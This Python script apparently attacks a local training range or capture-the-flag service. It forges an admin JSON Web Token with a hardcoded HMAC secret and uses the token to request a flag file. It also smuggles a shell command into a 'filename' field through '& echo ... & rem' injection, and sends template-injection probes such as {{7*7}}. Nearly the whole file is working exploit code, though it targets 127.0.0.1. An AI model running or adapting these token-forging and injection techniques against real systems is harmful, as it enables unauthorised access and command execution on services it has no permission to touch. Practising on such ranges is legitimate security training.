import http.client, json, base64, hmac, hashlib, time, os, random

HOST, PORT = "127.0.0.1", 8890
SECRET = b"range-demo-secret-do-not-reuse"

def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
def forge(sub="root", role="admin", tenant="t0", exp_off=3600):
    h = b64u(json.dumps({"alg":"HS256","typ":"JWT"},separators=(",",":")).encode())
    p = b64u(json.dumps({"sub":sub,"role":role,"tenant":tenant,"exp":int(time.time())+exp_off},separators=(",",":")).encode())
    sig = b64u(hmac.new(SECRET, f"{h}.{p}".encode(), hashlib.sha256).digest())
    return f"{h}.{p}.{sig}"

def req(method, path, body=None, token=None):
    c = http.client.HTTPConnection(HOST, PORT, timeout=12)
    h = {}
    if body is not None:
        data = json.dumps(body).encode(); h["Content-Type"]="application/json"
    else:
        data=None
    if token: h["Authorization"]="Bearer "+token
    c.request(method, path, body=data, headers=h)
    r = c.getresponse(); raw=r.read(); c.close()
    try: j=json.loads(raw)
    except: j=raw.decode("utf-8","replace")
    return r.status, j

tok = forge()
print("=== /health ===")
print(req("GET","/health"))

marker = "PROBE_6960_" + str(random.randint(1000,9999))
print("\n=== /api/render/run  (NO auth, harmless probe: semicolon+echo) ===")
st,j = req("POST","/api/render/run", {"filename": 'nonexistfile.txt" & echo ' + marker + ' & rem "'})
print("STATUS", st)
print(json.dumps(j, ensure_ascii=False)[:900])

print("\n=== /api/render/run with forged root JWT ===")
st,j = req("POST","/api/render/run", {"filename":"secret\\flag.txt"}, token=tok)
print("STATUS", st)
print(json.dumps(j, ensure_ascii=False)[:900])

print("\n=== render/run filename={{7*7}}  (template-eval test: expect NOT 49) ===")
st,j = req("POST","/api/render/run", {"filename":"{{7*7}}"})
print("STATUS", st, "| body:", json.dumps(j, ensure_ascii=False)[:500])

print("\n=== render/run filename=$(echo) style ${7*7} ===")
st,j = req("POST","/api/render/run", {"filename":"${7*7}"})
print("STATUS", st, "| body:", json.dumps(j, ensure_ascii=False)[:400])

print("\n=== /api/render/template at current level (expect 404 / L5+) ===")
st,j = req("POST","/api/render/template", {"template":"{{7*7}}"})
print("STATUS", st, "| body:", json.dumps(j, ensure_ascii=False)[:400])

print("\n=== confirm level ===")
print(req("GET","/health"))
